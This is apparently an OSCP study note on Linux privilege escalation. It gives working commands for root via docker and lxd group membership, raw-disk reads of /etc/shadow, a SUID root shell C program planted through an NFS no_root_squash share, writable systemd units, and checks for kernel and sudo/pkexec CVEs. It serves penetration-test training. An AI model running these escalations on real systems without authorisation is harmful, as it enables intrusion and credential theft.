---
tags: [oscp, privesc, linux, kernel, nfs, docker]
aliases: [Linux Kernel Exploits, NFS no_root_squash, Docker group, lxd]
---

# :LiBomb: Kernel, NFS, Docker & Misc

Back to [[00 - Linux PrivEsc MOC]]

Group memberships, mounts, and (last resort) kernel exploits.

## :LiUsers: Dangerous group memberships

Check `id` for these groups:

### `docker`
Member of `docker` = effectively root (mount host FS into a container as root).
```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

:: or
docker run -v /:/mnt --rm -it <existing_image> chroot /mnt sh

:: no images? pull one or:
docker images
```

### `lxd` / `lxc`
```bash
:: Build/import an alpine image, launch privileged, mount host /
lxc image import ./alpine.tar.gz --alias myimg

lxc init myimg r00t -c security.privileged=true

lxc config device add r00t mydev disk source=/ path=/mnt/root recursive=true

lxc start r00t

lxc exec r00t /bin/sh

:: inside: cd /mnt/root → full host filesystem as root
```

### `disk`
Raw access to the disk device → read/write any file.
```bash
:: find the root device, e.g. /dev/sda1
df -h

debugfs /dev/sda1

:: debugfs> cat /etc/shadow   (read)  — or write an SSH key
```

### `adm`
Read logs (may contain creds/useful info): `/var/log/*`.

### `sudo`/`wheel`
You can `sudo` — re-check `sudo -l` ([[03 - Sudo and SUID SGID]]).

## :LiSatelliteDish: NFS — no_root_squash

If an NFS export has `no_root_squash`, a file you create as root on your box stays root-owned on the share → drop a SUID root binary.
```bash
:: On target, find exports
cat /etc/exports

:: from kali
showmount -e <TARGET>
```
```bash
:: On KALI (as root), mount the share
mkdir /mnt/nfs

mount -o rw,vers=3 <TARGET>:/shared /mnt/nfs

:: Create a SUID root shell
cat > /mnt/nfs/shell.c <<'EOF'
#include <stdlib.h>
int main(){ setgid(0); setuid(0); system("/bin/bash -p"); return 0; }
EOF

gcc /mnt/nfs/shell.c -o /mnt/nfs/shell

:: root-owned + SUID because no_root_squash
chmod +s /mnt/nfs/shell
```
```bash
:: Back on TARGET (as low-priv user)
:: runs as root
/shared/shell
```

## :LiMonitor: Systemd / service escalation

```bash
:: Writable service unit or timer run as root
find / -name "*.service" -writable 2>/dev/null

find /etc/systemd -writable 2>/dev/null

:: Edit ExecStart to your payload, then (if allowed) restart; else wait for timer/reboot
```
> [!tip] Pair with `sudo -l` — if you can `sudo systemctl`, you can often get a root shell via a service or pager (GTFOBins `systemctl`).

## :LiBomb: Kernel exploits (LAST RESORT)

> [!warning] Risk of panic/instability
> Only after misconfig paths are exhausted. Match the exploit to the **exact kernel + distro**. Can crash the box — note state first.

### Identify
```bash
uname -a

cat /etc/os-release

:: Suggester on target or kali:
:: LES
./linux-exploit-suggester.sh

perl linux-exploit-suggester-2.pl
```

### Well-known candidates (verify kernel range!)
| Exploit | Rough range |
|---------|-------------|
| **DirtyCOW** (CVE-2016-5195) | Linux < 4.8.3 |
| **Dirty Pipe** (CVE-2022-0847) | Linux 5.8 – 5.16.x |
| **PwnKit / pkexec** (CVE-2021-4034) | polkit, almost universal (not strictly kernel) |
| **Sudo Baron Samedit** (CVE-2021-3156) | sudo < 1.9.5p2 (check `sudo --version`) |
| **OverlayFS** (various CVEs) | specific Ubuntu kernels |

> [!tip] **PwnKit (pkexec)** and **Baron Samedit (sudo)** are userland, far safer than kernel exploits, and extremely common. Check `pkexec` presence and `sudo --version` early.
```bash
:: PwnKit quick check
:: SUID present?
ls -la /usr/bin/pkexec

:: Baron Samedit check
:: segfault → likely vulnerable
sudoedit -s '\' $(python3 -c 'print("A"*1000)')
```

## :LiCircleCheck: This note's checklist
- [ ] `id` groups: docker / lxd / disk / adm?
- [ ] `/etc/exports` → no_root_squash?
- [ ] Writable `.service` / timer?
- [ ] `pkexec` SUID (PwnKit)? `sudo --version` (Baron Samedit)?
- [ ] Only then: kernel suggester → exact-match exploit

Everything condensed → [[99 - Linux PrivEsc Playbook]].

## :LiTriangleAlert: Common errors & fixes

> [!bug] NFS: can't mount the share from Kali
> You must be **root on Kali** to mount. Try `sudo mount -o rw,vers=3 <TARGET>:/share /mnt/nfs`. If vers=3 fails, try `vers=4` or `-o nolock`. Confirm the export with `showmount -e <TARGET>`.

> [!bug] NFS: SUID binary doesn't run as root on target
> - The export needs `no_root_squash` (check `/etc/exports`). With `root_squash`, root maps to nobody and the trick fails.
> - You must create the file **as root** on Kali so it's root-owned on the share. `chmod +s` it on Kali.
> - Target may mount `nosuid` — then SUID is ignored; use a different vector.

> [!bug] `docker run` → `permission denied` / `Cannot connect to the Docker daemon`
> You're not in the `docker` group or the daemon isn't running. `id` to confirm group; `docker ps` to test. If the socket is accessible but CLI missing, talk to `/var/run/docker.sock` directly (curl).

> [!bug] Docker: no local images to use
> `docker images` to list. If empty and no internet, use `docker run -v /:/mnt --rm -it <any-present-image> chroot /mnt sh`. Many boxes have `alpine`/`ubuntu` cached. If truly none, LXD or another vector.

> [!bug] LXD: image import / launch fails
> Ensure you're in the `lxd` group (`id`). Build/transfer a small Alpine image tarball, `lxc image import`, then `lxc init ... -c security.privileged=true`. If `lxd init` was never run, initialise storage first (`lxd init --minimal`).

> [!bug] Kernel exploit won't compile / crashes the box
> - **Match the exact kernel + distro + arch** (`uname -a`). A near-miss panics the machine.
> - Compile statically or on a matching box; missing headers break builds.
> - Prefer **userland CVEs** first: PwnKit (`pkexec`), Baron Samedit (`sudo`), Dirty Pipe — far safer than kernel LPEs.

> [!bug] PwnKit / Baron Samedit "not vulnerable"
> Check versions: `pkexec --version` / `dpkg -l polickit-1`, and `sudo --version`. Patched builds won't work — move to another vector.
